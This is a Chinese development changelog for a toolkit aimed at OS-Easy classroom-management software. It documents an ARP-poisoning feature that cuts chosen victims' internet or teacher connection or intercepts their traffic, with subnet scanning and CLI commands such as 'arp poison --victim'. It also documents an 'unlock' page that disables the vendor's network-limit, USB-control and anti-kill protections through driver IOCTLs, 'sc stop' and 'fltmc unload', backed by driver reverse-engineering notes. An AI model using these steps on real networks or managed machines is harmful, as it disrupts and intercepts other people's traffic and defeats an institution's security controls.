1. **`sc start NPCAP` 是否一次成功**：依赖「demand 启动 + 已签名」两点，但驱动绑 NIC 的过程没在 Windows 上看过；
2. **`Packet.dll` 是否需要额外注册表参数**（`AdminOnly`/`LoopbackSupport`）：字符串显示它会读 `Services/NPCAP/Parameters`，本项目未写这些值，缺省行为未验证；
3. **`os.add_dll_directory` + 绝对路径 `WinDLL` 在同目录有 `Packet.dll` 时能否解析**：按 Win10 行为应该可以，未实测；
4. **`sc create` 之后是否要求重启才让 NDIS 绑定**：理论上不需要，未实测。

如果第 1/4 条真需要重启，那是这条路的上限 —— 但那时**官方安装器也一样需要**，
区别在于本项目的做法能一条命令撤干净。

---

## 49. 修正（1.20.1：修复按钮为什么要藏起来 —— 不该藏）

安装/解包按钮在截图里看不到，原因是它们被写成**只在后端不可用时才 `grid_remove()` 出现**。
截图是在 Linux 上拍的，`AF_PACKET` + root 可用，后端健康，所以整行被隐藏了。

这是个设计错误，不是显示 bug：

| 问题 | 说明 |
|---|---|
| 入口不可发现 | 用户要先"失败"一次才能看到修复入口 —— 而他可能就是来看怎么修的 |
| 文档拍不到 | README 的截图永远缺这一行，等于这个功能在文档里不存在 |
| 无从判断状态 | 看不到按钮，也就无法区分"没这个功能"和"当前不需要" |

### 改法

- 三个按钮**常驻**在「① 环境检查」里，前面加一行小标签「Windows 缺后端时：」；
- 后端已就绪时**置灰**而不是隐藏，并在右边写明原因：
  「（当前后端已就绪，这三项只在 Windows 缺 Npcap 时用）」；
- 找不到安装器时写「（安装目录里没有 npcapSetup.exe，无法自动修复）」；
- 真需要修复时写「（点「解包并使用」即可，不需重启）」。

也就是说：**状态永远可见，能不能点由环境决定。** 这也是页面上其它地方的既有约定
（服务子页的两个按钮在 Linux 上就是"可见但置灰"）。

### 验收

| 检查 | 结果 |
|---|---|
| 截图 | `screenshot-arp.png` 重拍：三个按钮可见、置灰，右侧带原因说明 |
| smoke / arch / undef | ALL PASS / 166 模块 0 违规 / 0 问题 |

### 说明

Linux 上这三个按钮**永远是灰的**，这是对的：AF_PACKET 已经能用，再装 Npcap 没有意义。
要在 Windows 上看到它们可点，得满足：不是 Linux、后端探测失败、且安装目录里有 `npcapSetup.exe`。

## 50. 本版改进（1.21.0：ARP 从「一个动作」补成「一组能力」，并且不让用户猜）

### 起因：两件互相印证的事

1. 界面把参数叫「教师机 IP」，而机制的实质是「冒充任意 IP」。用户根本想不到**填网关就能断外网** ——
   名字把通用机制锁死在一种叙事里；
2. 想断网时才发现：只能毒一台、只能毒一个方向、MAC 得先自己 ping 出来、忘了点「恢复」就留个烂摊子。

于是这一版补齐能力，同时把「怎么用」直接写在页面上。

### 能力：五种场景

| 场景 | 冒充谁 | 结果 |
|---|---|---|
| 只让它断外网 | 它的网关 | 出网全断，同网段互 ping 仍通 |
| 上下行都断 | 网关 + 反向冒充受害机 | 上下行都不通（回程进不来） |
| 只让它连不上教师机 | 教师机 | 教学系统掉线，上网正常 |
| 冒充任意 IP | 自定 | 发往该 IP 的流量被丢弃 |
| 中间人（仅 Linux） | 网关 + 反向 + 开转发 | 流量经本机转发，不断网 |

「双向」是**两个相反方向**，所以恢复也必须两个方向都发对 —— 只恢复一边等于只通一半。
计划层直接把每个方向列出来（`domain/arp_plan.py`），界面和 CLI 共用同一份判断。

### 能力：主动扫描网段

以前要先 `ping` 目标才有 MAC，这正是「加了功能却没人会用」的典型。现在直接发 ARP 请求把整段
活机器问出来（1~2 秒），列表里勾选即可：

| 平台 | 发 | 收 |
|---|---|---|
| Linux | AF_PACKET（`ETH_P_ARP`） | 同一个 socket，`settimeout(0.2)` 轮询 |
| Windows | Npcap `pcap_sendpacket` | 本版新补 `pcap_next_ex` 接收循环（`arp_l2.recv`） |

### 修复：Windows 上原来选不到网卡

`list_ifaces()` 只读 `/sys/class/net`，在 Windows 上恒为空 —— 也就是说装了 Npcap 也选不到网卡，
页面等于空的。本版新增 `platform/win/netinfo.py`：

- `GetAdaptersAddresses`（ctypes，按 LLP64 宽度写死）拿 友好名 / GUID / MAC / IP / 前缀 / 网关；
- Npcap 设备名由 GUID 拼成 `\Device\NPF_{GUID}`，**发帧用 device、显示用 name**，两者不再混用；
- 退路：`getmac /v /fo csv` + `netsh interface ipv4 show interfaces`（拿不到 IP/网关，但至少能选）；
- 邻居表走 `arp -a`，按 OEM 代码页解码（`cp936` → `mbcs` → `utf-8`），并过滤广播/组播。

### 修复：三处「让人不知道该怎么用」

| 问题 | 表现 | 改法 |
|---|---|---|
| 场景切换只隐藏输入框 | 「教师机 IP」「要冒充的 IP」标签还挂着，像是没填 | 标签与输入行一起 `grid_remove` |
| 高级参数 / netns 实验本该折叠 | `_build` 里的 `grid()` 把 `grid_remove()` 覆盖了，两项常驻展开，把日志挤出屏幕 | 初始不 grid，由 `_toggle_*` 负责 |
| 进页面受害机列表是空的 | 得先点「扫描网段」才知道有哪些机器 | 进页面即读邻居表，并按当前网卡过滤 |
| **单栏布局把空间用反了** | 1500px 宽的窗口右侧空白一大片，而受害机列表和日志被压成一条 | 改双栏：左「要做什么 + 选目标」、右「执行 + 日志」；列表与日志都随栏高伸展（`sticky="nsew"` + 行权重） |

另外网关不再出现在受害机列表里 —— 它是「被冒充的对象」，不是「要断网的人」，双向场景已自动为它
生成反向方向；把它列出来只会多一条「与要冒充的 IP 相同，已跳过」的噪音。

### 收尾：默认不留烂摊子

- 「停止后自动恢复」默认**勾选**；
- 关窗口时 `shutdown()` 再兜底恢复一次（每个方向 2 遍）；
- 恢复按**实际投过的方向**逐条进行（`_dirs`），不是按当前界面上的选择；
- 缺真实 MAC 的方向会跳过，并在计划阶段就提前警告「只能等缓存过期」。

### CLI：去掉会误导人的演示默认值

旧 `arp poison` 默认 `--victim 10.13.0.57 --teacher-ip 10.13.0.200`，直接跑就对着不存在的地址发帧，
报错看起来像「对方没响应」。现在五个动作都不给示例 IP，缺参数就直接说缺什么：

```bash
python3 main.py arp env
python3 main.py arp scan --cidr 192.168.1.0/24
python3 main.py arp poison --victim 192.168.1.9 --scene gateway
python3 main.py arp restore --victim 192.168.1.9 --spoof 192.168.1.1
python3 main.py arp lab
```

### 结构：页面按四段拆成包

`app/gui/pages/arp.py`（470 行，环境/修复/场景/目标/循环/实验全在一个文件）→ `pages/arp/`：
`env.py`（① 环境与三条修复）、`target.py`（② 场景 + ③ 目标）、`run.py`（④ 执行）、`tab.py`（容器）。
核心逻辑下沉到 `features/discovery/arp.py` 与 `domain/arp_plan.py`，GUI 只剩编排。

### 验证：netns 里真跑了一遍

不能只靠读代码判断「能不能断网」。在独立命名空间 + veth 对里实测：

```
me 3A:D3:D0:9D:A3:42   victim 72:12:DA:B3:3A:10   10.99.0.99 在网关侧
ping 10.99.0.99 before          → True
neigh before                    → lladdr 3a:d3:d0:9d:a3:42 REACHABLE
poison(3 帧)                    → 受害机捕获 3 个 op=2 sha=AA:BB:CC:00:00:99
neigh after poison              → lladdr aa:bb:cc:00:00:99 REACHABLE
ping after poison               → False        ← 断网生效
restore(3 帧)                   → neigh 回到 3a:d3:…  ping → True
```

顺带验证了扫描：`scan_cidr('10.99.0.0/24')` 只返回真实在线的那台，MAC 正确。

### 验收

| 项 | 结果 |
|---|---|
| arch / undef | **173 模块** 0 违规、0 问题 |
| selftest | OK |
| smoke（新增 4 条） | ALL PASS —— 场景计划、二层帧与网段解析、Windows 文本解析、CLI 接口 |
| gui_smoke（新增断言） | OK —— 五场景单选、字段显隐、缺受害机禁点、双向缺网关 MAC 报错、自动恢复默认开 |
| 截图 | 21 张；新增 `screenshot-arp-both.png` |
| netns 端到端 | 投毒 → 缓存改写 + ping 失败；恢复 → 立刻通 |

### Windows 真机验证：已用 GitHub Actions 跑过（结论见 §51）

这个版本把「只能靠猜」的几项搬到 `windows-latest` 上实测了。结论如下，细节与日志见 §51：

| 之前未验证的项 | 现在 |
|---|---|
| `GetAdaptersAddresses` 真实枚举 | ✅ 2 块网卡，MAC / IP / 前缀 / 网关 / NPF 设备名全对 |
| 官方安装器 `/S` 是否需重启 | ✅ 返回 0，**立刻可用，不重启** |
| `sc create` + `sc start` 装驱动 | ❌ `error 31`（LWF 必须经 INF）→ 已从界面移除该路径 |
| `pcap_next_ex` 收包 | ✅ 1.5 秒内收到 ARP 帧 |
| `pcap_sendpacket` 发帧 | ✅ 42 字节发出 |
| 扫描网段 | ✅ `/20` 自动收窄到 `/24`，扫到 2 台 |
| `Packet.dll` 是否要注册表值 | ✅ 不需要（wpcap 从 System32\Npcap 载入即可） |
| 开了 DAI / DHCP Snooping 的交换机 | 仍未验证 —— 托管 runner 上没有这种交换机 |

## 51. Windows 真机验证（1.21.0：GitHub Actions）

ARP 页有一半代码是 Windows 专属路径，开发机是 Linux，只能靠「读代码」下结论 —— 这次把它们搬到
真实的 Windows runner 上跑。仓库 `NYskyfox/Os-Easy`（私有）里新增：

| 文件 | 作用 |
|---|---|
| `.github/workflows/win-arp-verify.yml` | `windows-latest` × Python 3.8/3.11 矩阵，稀疏检出（只拉 `toolkit/` 与安装器） |
| `tools/ci_win_arp.py` | 19 项检查，结论写进 Job Summary，纯逻辑失败才让流水线变红 |
| `scripts/ci/push_arp_verify.py` | 用 Git Trees API 提交（仓库 `samples/` 有 330MB，不值得为两百个小文件全量克隆） |

### runner 环境

```
Microsoft Windows Server 2025 (10.0.26100) Datacenter
Image: windows-2025-vs2026 / Python 3.11.9 与 3.8.10 / 管理员=True
网卡: Ethernet 4 10.1.0.9/20 gw 10.1.0.1（Hyper-V），vEthernet (nat) 172.31.96.1/20
```

### 结果（py3.11 那次，py3.8 同样通过）

| 检查 | 结论 | 说明 |
|---|---|---|
| 场景计划 | ✅ | 五场景方向数 `{gateway:1, both:2, teacher:1, custom:1, mitm:2}` |
| 二层帧 | ✅ | 42 字节构造/解析一致 |
| `GetAdaptersAddresses` | ✅ | **2 块网卡**，MAC/IP/前缀/网关全对 |
| `arp.ifaces` | ✅ | NPF 设备名由 GUID 正确拼出 |
| 官方安装器 `/S` | ✅ | **返回 0，装完立刻可用，不重启** |
| 后端可用 | ✅ | `winpcap（System32\Npcap\wpcap.dll，NPCAP 驱动已加载）` |
| `pcap_findalldevs` | ✅ | 3 个设备 |
| `pcap_sendpacket` | ✅ | 向 10.1.0.1 发出 42 字节 |
| `pcap_next_ex` | ✅ | 1.5 秒内收到 1 帧（ARP 1） |
| 扫描网段 | ✅ | `/20` 收窄成 `/24`，扫到 2 台 |
| `sc create` + `sc start` 装驱动 | ❌ 如预期 | `error 31`：LWF 必须经 INF 注册 |

### 这次真机跑出来的四个 bug（都已修）

| # | 问题 | 真机症状 | 修法 |
|---|---|---|---|
| 1 | `copy` 是 cmd.exe **内建命令**，`subprocess` 直接调会 `WinError 2` | 驱动没复制过去，`sc create` 却建了个空壳服务，`sc start` 报错 2 | `_run_cmd` 里把 `copy` 交给 `shutil.copyfile` |
| 2 | 解包时按「节区末尾」算长度，**把证书表截掉了** | 驱动没签名 → `error 193`（不是有效 Win32 程序） | `_pe_at` 追加 `IMAGE_DIRECTORY_ENTRY_SECURITY`（文件偏移，非 RVA） |
| 3 | `driver_state()` 只认旧 WinPcap 的 `npf` | 「解包」装好了 `NPCAP`，界面仍报「驱动文件不在」 | 同时识别 `NPCAP` / `npf` |
| 4 | 扫描对 `/16`、`/20` 直接报错 | 机房/校园网常见这种掩码，等于扫不了 | 新增 `scan_scope()`：过大时收窄到本机 `/24` |

另外两处是**验证脚本自己**的 bug，也一并修了：`import subprocess` 漏写（异常还被 `try` 吞掉，导致 ping 与安装器都「静默失败」）、
以及把「非虚拟网卡」当成硬条件（托管 runner 上全是虚拟网卡）。

### 被证伪的设计

**「解包并用：不装安装器、不重启」不成立。** 依据是 `StartService` 返回 `error 31`，而同一台机器上
官方安装器一次成功 —— 差别只在 INF 注册：

- `sc create ... type= kernel` 只往 SCM 注册一个服务，不告诉 NDIS「这是个 LWF，请绑定到哪块网卡」；
- 安装器走 `netcfg`/`pnputil` 装 INF，NDIS 才会创建协议实例。

所以界面只留「跑官方安装器」这条路，并且它**确实不需要重启**（这也是机房那台「硬件还原」机器唯一能用的方式）。

### 怎么复跑

```bash
# 本地：先把代码与工作流推到仓库（只新增文件，不改已有工作流）
GITHUB_TOKEN=*** python3 scripts/ci/push_arp_verify.py
# 或手动：Actions → arp / win verify → Run workflow
```

Workflow 支持 `portable` / `scan` / `run_installer` 三个开关；`run_installer` 默认开，
因为它才是能真正把后端装起来的那一步。

## 52. 附带查清：OeNetLimit 为什么「停得掉、起不来」（1.21.0）

用户在真机上 `sc stop OeNetLimit` 之后无法 `sc start`，只记得报错和「路径」有关。这一轮用静态分析 +
GitHub Actions 真机复现把它钉死了，完整记录见 [`docs/analysis/oenetlimit-reload.md`](docs/analysis/oenetlimit-reload.md)。

### 结论

**这是一个每次开机只能加载一次的驱动。** 报错是 `StartService FAILED 2`，
而 2 并不是「文件找不到」，是内核返回的 `STATUS_OBJECT_NAME_NOT_FOUND` 被 SCM 映射的结果 ——
在 runner 上实测的映射表可以证明这一点：

| NTSTATUS | Win32 | 含义 |
|---|---|---|
| `0xC0000034` | **2** | 对象名未找到 ← 实际发生的 |
| `0xC0000001` | 31 | 一般失败（驱动自己的 `CreateDevice failed` 分支） |
| `0xC0000035` | 183 | 名字冲突 |
| `0xC0220009` | 2150760457 | WFP 已存在（**不是 2**，所以与 WFP 冲突无关） |

### 排除了什么

| 猜测 | 证据 |
|---|---|
| 文件/路径不对 | 失败瞬间 `Test-Path=True`，`sc qc` 的 `BINARY_PATH_NAME` 正确 |
| 签名问题 | 驱动与 `.cat` 均 `Valid`（签名者：武汉噢易云计算股份有限公司） |
| 设备名冲突（第一次） | `\\.\OeNetLimit` 打不开（Win32 2），符号链接已删 |
| 服务项坏了 | 删服务重建、甚至换服务名 `OeNetLimitAlt`，仍报 2（残留是全局的） |
| WFP 注册冲突 | 映射表证明 FWP 错误码不是 2；且 sublayer 卸载后命中从 3 降到 0 |

### 静态分析发现的两个真实缺陷

1. **删 callout 的分支条件写反了**：`FUN_00011f88` 里删 filter 用 `JZ`（ID≠0 才删，正确），
   删 callout 却用 `JNZ`，并且传入的 ID 恒为 0 —— 真实 callout 从不删除。运行时证据：
   停止后 `netsh wfp show state` 里 callout GUID 命中 4→2，sublayer 命中 3→0。
2. **失败路径没真正清掉设备对象**：第一次失败后再启动变成 31（`CreateDevice failed`），
   说明 `\Device\OeNetLimit` 被占住了 —— 具体哪一次清理没生效需要 WinDbg `!object` 才能确认。

### 实际怎么办

| 做法 | 结果 |
|---|---|
| 停掉后不启动 | 网络限制失效，系统正常 |
| 停掉后 `sc start` | 失败（错误 2），本次开机内不可恢复 |
| 删服务重建 / 换服务名 | 仍失败 |
| `pnputil` / `netcfg` 重装 | 在本环境挂起无响应（2009 年的 INF 不适配新系统） |
| 重启 | 恢复 |

所以：**要么别动这个服务，要么接受必须重启才能恢复**。如果将来要在工具箱里加相关功能，
应该做成「检测到 OeNetLimit 处于 STOPPED 且本次开机曾运行过 → 提示需要重启」，而不是提供「重启服务」按钮。

### 复现入口

```bash
GITHUB_TOKEN=*** python3 scripts/ci/push_arp_verify.py   # 推送 ci/oenetlimit_restart.ps1 与工作流
# Actions → oenetlimit / restart → Run workflow
```

脚本会分别在 `System32\drivers` 与 `%TEMP%` 各装一轮、每次启动前记录 `Test-Path`/`sc qc`/设备探测、
失败后换服务名对照，并打印上面的 NTSTATUS 映射表。

## 53. 附带查清：easyusbflt 为什么管理员也 stop 不掉（1.21.0）

完整记录见 [`docs/analysis/easyusbflt-not-stoppable.md`](docs/analysis/easyusbflt-not-stoppable.md)。

### 结论

`sc stop easyusbflt` 报 **1052（The requested control is not valid for this service）**，
**不是拒绝访问**（那会是 5）。而且这是一个**一次性转折**：

| 时点 | 状态标志 | 结果 |
|---|---|---|
| 刚启动 | `RUNNING (STOPPABLE, …)` | — |
| 第一次 stop 之后 | `RUNNING (NOT_STOPPABLE, …)` | 1052 |
| 之后任意次（含 SYSTEM） | 仍是 `NOT_STOPPABLE` | 立即 1052 |

即：**第一次确实去卸载了、驱动侧没卸成功，SCM 随即把这个服务锁成「不可停」**，本次开机内不再尝试。

### 排除项

| 猜测 | 证据 |
|---|---|
| DACL 不给管理员 STOP 权限 | `sc sdshow` 里 BA 有 `RP`（SERVICE_STOP） |
| 驱动没有卸载例程 | 静态：`MOV [RBX+0x68], 0x16694`（0x68 = DriverUnload），且 `RBX` 全程未被改写 |
| 1052 来自某个 NTSTATUS | runner 实测映射：`0xC0000010→1`、`0xC000004F→282`、`0xC0000022→5`，**没有 1052** |
| 它是 minifilter | `fltmc filters` 里没有它；导入表无 `fltmgr.sys` |
| 设备名被占 | `\\.\easyusbflt` 打不开（Win32 2），没有 DOS 链接 |

### 它是什么

**WDM 设备过滤器**：按 `\DRIVER\*USB*` 模式往 `USBSTOR` / `usbhub` / `usbccgp` / `hidusb` /
`usbprint` / `usbaudio` / `usbvideo` / `DisplayLinkUsbPort` 等驱动栈上挂过滤设备，做 USB 管控。
自带设备对象 DACL `D:P(A;;GA;;;SY)(A;;GA;;;BA)`（只允许 SYSTEM 与管理员，正常写法）。

卸载例程（0x16694）很短：取锁 → 调 `0x1225c`（摘设备栈/释放引用）→ 尾调用释放锁。
最可能的原因是**摘链不完整**：还有设备栈挂着它的过滤设备，`NtUnloadDriver` 因此失败。

### 实际怎么办

| 做法 | 结果 |
|---|---|
| 再 `sc stop`（管理员或 SYSTEM） | 1052，直到重启 |
| `fltmc unload` | 不适用（不是 minifilter） |
| 直接 `NtUnloadDriver` | 管理员令牌缺 `SeLoadDriverPrivilege`，返回 1314；提权后仍受同一卸载失败限制 |
| 重启 / 禁用开机启动 | 唯一可靠方式 |

要精确到「哪个设备栈没摘掉」，需要真机 WinDbg：`!drvobj easyusbflt 2` + 在卸载例程下断点单步。

### 复现入口

```bash
GITHUB_TOKEN=*** python3 scripts/ci/push_arp_verify.py
# Actions → easyusbflt / stop → Run workflow
```

## 54. 不重启能否停掉 OeNetLimit / easyusbflt（1.21.0）

完整记录见 [`docs/analysis/stop-drivers-without-reboot.md`](docs/analysis/stop-drivers-without-reboot.md)。

| 服务 | 不重启能否停掉 | 依据 |
|---|---|---|
| **OeNetLimit**（WFP callout） | **能** | `sc stop` 成功，`STATE: STOPPED`，网络限制立即失效 |
| **easyusbflt**（WDM 设备过滤器） | **不能** | SCM 1052 粘性 → `NtUnloadDriver` 被 `0xC0000061` 挡回 → 删服务也被 1072 卡住 |

### 三层堵死（easyusbflt）

1. **SCM 层**：第一次 `sc stop` 报 1052 后服务被标成 `NOT_STOPPABLE`，之后不再尝试。
   1052 不是任何 NTSTATUS 映射来的（实测 `0xC0000010→1`、`0xC000004F→282`、`0xC0000022→5`），
   服务 DACL 里 BA 有 `RP`，**不是权限问题**。
2. **内核层**：以 SYSTEM 身份启用 `SeLoadDriverPrivilege`(LUID=11) 后直调 `NtUnloadDriver`，
   仍返回 `0xC0000061`（STATUS_PRIVILEGE_NOT_HELD）。
3. **服务层**：驱动还在跑时 `sc delete` 会把服务挂成 `DELETE_PENDING`，之后 `sc create` 报 1072。

### 还能做什么

| 方案 | 效果 | 代价 |
|---|---|---|
| `sc config easyusbflt start= disabled` | 下次开机不加载 | 需要一次重启；还原卡下要用穿透写入 |
| `sc stop OeNetLimit` | 网络限制立即失效 | 不能再 start |
| `Disable-PnpDevice` 禁 U 盘 | 绕过 USB 管控 | 该设备不可用 |
| 逆出 `IRP_MJ_DEVICE_CONTROL`(0x167fc) 的放行控制码 | 最干净 | 需继续逆向 |

**结论**：不重启时 `easyusbflt` 只能「下次不启动」或「绕过功能」，无法卸下已加载的驱动对象；
`OeNetLimit` 可以直接停。若机器有还原卡，`start= disabled` 这类改动重启即丢，必须在穿透模式下写。

## 55. OeNetLimit 停了之后能否不重启重新打开？（1.21.0）

完整记录见 [`docs/analysis/oenetlimit-restart-without-reboot.md`](docs/analysis/oenetlimit-restart-without-reboot.md)。

**结论：不能。** 停掉之后用户态没有任何手段让它重新加载，唯一办法是重启。

| 尝试 | 结果 |
|---|---|
| `sc stop OeNetLimit` | ✅ 成功（网络限制立即失效） |
| `sc start` | ❌ 错误 2（`STATUS_OBJECT_NAME_NOT_FOUND` 的映射） |
| 清掉残留 WFP callout 后 `sc start` | ❌ 仍错误 2（删除本身返回 0，WFP 命中归零） |
| 删服务重建 / 换服务名 | ❌ 仍错误 2 |
| 换映像文件名（`OeNetLimitAlt.sys`） | ❌ 错误 **31**（DriverEntry 的 `InitWfp/CreateDevice failed` 返回码） |
| `\??\GLOBALROOT\Device\OeNetLimit` 探测 | 打不开（err 2）→ **不是**设备名泄漏 |

### 结论的边界

- 静态分析确定：DriverEntry 两个失败分支都返回 `0xC0000001`(31)，只有 `PsSetCreateProcessNotifyRoutine`
  会把 NTSTATUS 原样上抛——**第一次重启的「2」来自它**；之后每次失败都在内核留状态，于是变成 31。
- 要精确定位是哪个内核对象，必须 WinDbg（`!drvobj OeNetLimit 2` + 在 `0x19008` 下断点）。
  驱动只用 `DbgPrint`，CI 拿不到。

### 实际建议

| 场景 | 做法 |
|---|---|
| 只想临时解除网络限制 | `sc stop OeNetLimit`，到下次重启前限制一直关着 |
| 必须保留限制功能 | **不要停它** |
| 机房有还原卡 | 重启会把驱动安装一起还原，等于回到初始状态 |
| 需要频繁开关 | 不可行；厂商控制台走的是设备 IOCTL，不是 SCM |

---

## 56. 本版改进（1.22.0：解锁页从「三类」扩到「十个动作」，并且都按真机驱动码实现）

### 为什么要改

上一版解锁页只有三件事（键盘循环放行、USB、网络），而且在两处与真机不符：

1. **网络清零只清了 `+0x3F`/`+0x40` 两个字节**。静态分析（`reports/drivers/30_KERNEL_USB_NET_MISC.md`）证明这两位是**选表开关**：清 0 会切到表 A 并按表 A 做 DROP，等于继续受限。正确做法是整块 `0xF534` 写 0。
2. **键盘只认 `\\.\OeKbdFilter`**。全包扫描确认没有任何客户端用这个设备名——厂商客户端走的是 `\\.\Kbd`（`\Device\KeyboardClass0`），把同一个私有码 `0xB2004` 顺键盘类栈下发，由 `KbFilter` 过滤驱动拦下。只认过滤器设备，在「过滤器没挂上但别名还在」的机器上会误报不可用。

顺带把「黑屏锁死」也覆盖了：那不是键盘锁，是 `systemoper.dll!SYS_LockScreen` 切到了空桌面 `MCLOCK Desktop`，得用 `SwitchDesktop` 切回来。

### 新增的七个动作

| 动作 | 依据 |
|---|---|
| 切回默认桌面（解黑屏/锁屏） | `OpenInputDesktop` → `SwitchDesktop`，对应 `MCLOCK Desktop` |
| 清理残留 Kbd 别名 | `LockKeyboard` 用 `DefineDosDevice` 建映射却从不删除 |
| 清特殊键掩码（原来藏在勾选项里，现在独立成行） | `0xB2048` + 32 字节零填充 |
| USB 存储重新枚举（从 USB 解锁里拆出来） | 管控期间设备会被 PnP 标 offline |
| 停止应用管控 ProcFireWall | `0x222008` 停止进程事件推送 |
| 停止反杀进程保护 ssdtTookit | `sc stop`（MMPC 重启后会被装回，属临时解除） |
| 卸载反杀目录保护 mmcprotect | `fltmc unload`（失活，镜像驻留到重启） |

### 界面怎么变

十行动作分四组（输入与桌面 / 网络 / USB / 服务与进阶），每行右侧一枚「可用 / 不可用」标记，顶部显示「n/10 个动作当前可用」并带「刷新状态」。默认勾选四个最常用的（键盘放行、切回桌面、网络清零、USB 关闭），另有「一键全部解锁」「全选 / 全不选」。

下半部分保留原来的「键盘循环放行」（周期默认 400 ms），因为屏幕广播会反复加锁，单次放行顶不住。

### 代码结构（页面不再直接碰 ctypes）

```
domain/unlock_plan.py            动作注册表（唯一事实来源，页面与 CLI 共用）
features/unlock/actions.py       执行器 + survey 体检；backend 可注入，非 Windows 可测
platform/win/drv_ctl.py          设备打开 / IOCTL / 错误码翻人话
platform/win/netlimit_ctl.py     OeNetLimit 策略块读写
platform/win/usbflt_ctl.py       easyusbflt 开关 + USBSTOR 重枚举
platform/win/procfw_ctl.py       ProcFireWall 停止
platform/win/desktop_unlock.py   桌面切换 + Kbd 别名清理
platform/win/scm.py              sc / fltmc 结构化封装
app/gui/pages/unlock/            页面（tab.py）
app/cli/unlock.py                oseasy unlock --list / --status / --run
```

### 新增 CLI

```
python3 main.py unlock --list              # 十个动作与说明
python3 main.py unlock                     # 体检（等价 --status）
python3 main.py unlock --run net,usb       # 按组跑
python3 main.py unlock --run kbd_release,desk_unlock
python3 main.py unlock --run all --dry-run # 只看会跑哪些
```

### 视觉核验：把图标存成 PNG 传回来

数值能证明「不是纯色、不是全透明」，但**证明不了颜色对不对**——这次的 bug 图标有 65 种颜色、
alpha 正常，只有看色相才发现。所以在探针里加了 `--dump-dir`：把每个图标原样写成 PNG，
工作流用 `actions/upload-artifact` 传回来，下载后直接看图。

<p align="center">
  <img src="docs/screenshot-icon-check.png" alt="Windows 真机取到的图标（8 倍放大）" width="760">
</p>

这张图就是 windows-latest 上的实拍（8 倍最近邻放大）：

| 图标 | 内容 | 结论 |
| --- | --- | --- |
| `folder-CHOSEN` | 黄色文件夹 | 当前实现 |
| `folder-empty+attr` | 蓝方块 + 灰硬盘 | **旧实现**，就是用户看到的样子 |
| `folder-drive-root+attr` | 与上一张逐像素相同 | 证实空路径等于盘根 |
| `folder-systemroot-real` / `windir-real` / `folder-fake+attr` | 黄色文件夹 | 三种可用取法 |
| `type-dir` | 黄色文件夹 | 列表里真正用的那个 |
| `type-*` | dll 齿轮 / exe 窗口 / PDF / PNG / TXT / ZIP | 文件图标都正常 |

有了这条通道，「图标对不对」这类问题以后不必等真机反馈：推一次工作流、下载 artifact、
看图即可判定。

### 自检

新增 4 条：动作表（分组/顺序/未知键/默认勾选）、网络策略块布局与「整块清零才算放行」、执行器（假后端 + 单步异常不拖垮整批）、`unlock` 子命令接口。
GUI 冒烟改为断言「十行勾选框 + 十枚状态标记 + 默认勾选与注册表一致 + 全不选会被拦 + 单项执行能收尾 + 刷新状态有结果 + 循环能起停」。截图已重拍。

### 未在本环境验证的部分

- 所有 IOCTL 都**没有**在真机跑过（本环境为 Linux）。设备打不开时页面会给「设备不存在 / 权限不足」的明确原因，但「清零后是否真的能上网」需要机房里验一次。
- `0x9C412410` 与 `0x122048` 的语义来自驱动静态分析；`easyusbflt` 的控制设备是**按需创建**的，没有受管设备时打不开属正常。
- `fltmc unload mmcprotect` 之后镜像仍在内存，能否删除 `.sys` 未验证（驱动里没有 `DriverUnload`）。

---

## 57. 实测对比（1.22.0 附：直连 IOCTL 与原厂 DLL 的差异，2026-11-29）

在 `windows-latest` 上开了两个工作流各跑一遍（`win-unlock-ioctl` / `win-unlock-vendor`），判据是**每一步之后真实外网通不通**，不是返回值。

| 项 | 本项目（`DeviceIoControl 0x122048`） | 原厂（`OeNetlimit.dll`） |
|---|---|---|
| 装驱动 | `sc create`+`sc start` → RUNNING，**不需要 INF** | 同左 |
| 关网 | 置 `+0x3F=1` → **断网**（curl rc=28） | `DisableInternet()` → **断网** |
| 开网 | 整块 `0xF534` 全 0 → **恢复**，回读全 0 | `EnableNet()` → **恢复**，但留下 `0x41=1` 与 `0x45..48=FF` |
| 驱动内写入 | 断网只写 `0x3F`；放开写全 0 | 断网还多写一条「全 IP」黑名单 |
| 返回值 | TRUE/FALSE + `GetLastError`，**可判** | `0x1_80055901`、`GLE=0`，**不可判** |
| 依赖 | 只要求设备能打开 | 要 DLL 在位且位数匹配 |
| 原厂能做而本项目尚不能 | — | 限速（`SetSpeed`）、白名单（`SetWhiteIP/Port/Url`）、反 ARP |
| USB | `\\.\EasyUsbflt` err=2（无受管设备） | `EasyUsb_StopWorking()` RC 576（同样打不开） |

三条被实测推翻/修正的旧结论（详见 `reports/drivers/50_UNLOCK_COMPARE.md`）：

1. 「清掉 `+0x3F/+0x40` 会走表 A 并 DROP」——**错**。全 0 = 放行；`+0x3F=1` 单独即断网。
2. 「`easyusbflt` 1052 是因为 StartType=1」——**不成立**。demand-start 建服务后 `sc stop` 仍 1052。
3. 「原厂 DLL 的返回值能判成败」——**不能**，返回的是 `0x1_80055901` 这类值而副作用是真的。

结论：**保持直连 IOCTL**。它是零依赖、错误明确、驱动升级也不受影响的那条；要补的是「限速 / 只放开指定 IP」这类 DLL 才有语义，而不是把整条路换掉。

复现：`python3 scripts/ci/push_unlock_probe.py`（含二进制载荷，走 Blobs API），然后手动 dispatch 两个工作流。

---

## 58. 解锁页优化（1.22.2：执行区上移 + 循环通用化 + 不可用置灰 + 去掉重复）

### 1. 左列与日志之间那条空白

两列 `grid` 的 `weight=3:2` 被日志控件自身的建议宽度带偏——`LogPanel` 里的 `Text` 默认要 80 列，列的最小宽度被它撑大，多余空间再按权重分，结果左列右侧就空出一条。

改用 `ttk.Panedwindow`（`add(left, weight=3)` / `add(right, weight=2)`）：按权重分配、没有建议宽度干扰，**还能拖动分隔条**。

### 2. 不可用的动作要变灰

体检结果现在同时作用到控件：`Checkbutton.state(['disabled'])` 或 `['!disabled']`，已勾选但随后变成不可用的会被自动取消勾选；「全选」也跳过不可用项。日志里逐条写原因（设备不存在 / 权限不足 / 非 Windows）。

### 3. 键盘解锁确实重复了

旧页面有两条键盘入口：「键盘放行一次」动作 + 下半部分的「键盘循环放行（开始/停止/立即一次）」，而「立即一次」就是同一个 IOCTL。

现在只剩动作表里的两项（**键盘放行一次** / **清特殊键掩码**），独立的键盘循环面板整个删掉——**循环改由顶部执行区提供，对勾选项整体生效**，键盘只是其中一个用途。

### 4. 执行区上移 + 自定义循环

顶部「执行」框现在是：状态 + 刷新 → 执行勾选项 / 一键全部解锁 / 全选 / 全不选 → **循环：每 [400] 毫秒** + 开始/停止 + 步骤等待 → 循环状态与说明。

循环由新的 `features/unlock/loop.py`（`LoopRunner`）驱动：

